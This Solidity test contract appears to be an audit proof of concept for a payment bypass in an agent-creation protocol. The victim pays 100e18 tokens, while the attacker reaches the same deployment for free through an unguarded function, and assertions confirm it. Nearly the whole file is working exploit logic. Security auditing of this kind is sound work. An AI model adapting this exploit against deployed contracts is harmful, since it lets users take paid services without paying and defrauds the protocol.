// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_594_L11_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Admin configures paid agent creation (normal protocol state)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        address victim = makeAddr("victim");
        address attacker = makeAddr("attacker");
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Victim pays the required 100e18 for agent creation (normal use)
        mockToken.mint(victim, 100e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), 100e18);
        bytes32 paidReq = blueprint.createAgentWithToken(
            keccak256("victim-project"), "proposal", address(0), "https://x.io", address(mockToken)
        );
        vm.stopPrank();
        assertTrue(paidReq != bytes32(0), "paid creation failed");
        assertEq(mockToken.balanceOf(victim), 0, "victim should have paid");

        // Attacker obtains the identical service (project + private deployment
        // request with itself as worker) for free via the unguarded path.
        bytes32 freePid = keccak256("attacker-project");
        bytes memory data = abi.encodeCall(
            BlueprintCore.createProjectIDAndPrivateDeploymentRequest,
            (freePid, "proposal", attacker, "https://x.io")
        );
        bool ok = _bypass("freeAgentCreation", address(blueprint), data);
        assertTrue(ok, "free creation path blocked");

        // Attacker completes the full deployment lifecycle without paying anything
        bytes32 freeReq = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(freeReq != bytes32(0), "no free request created");

        vm.startPrank(attacker);
        blueprint.submitProofOfDeployment(freePid, freeReq, "proof");
        vm.stopPrank();

        (BlueprintCore.Status st, address w) = blueprint.requestDeploymentStatus(freeReq);
        assertTrue(st == BlueprintCore.Status.GeneratedProof, "proof not accepted");
        assertTrue(w == attacker, "attacker not worker");
        assertEq(mockToken.balanceOf(attacker), 0, "attacker paid nothing");
    }
}
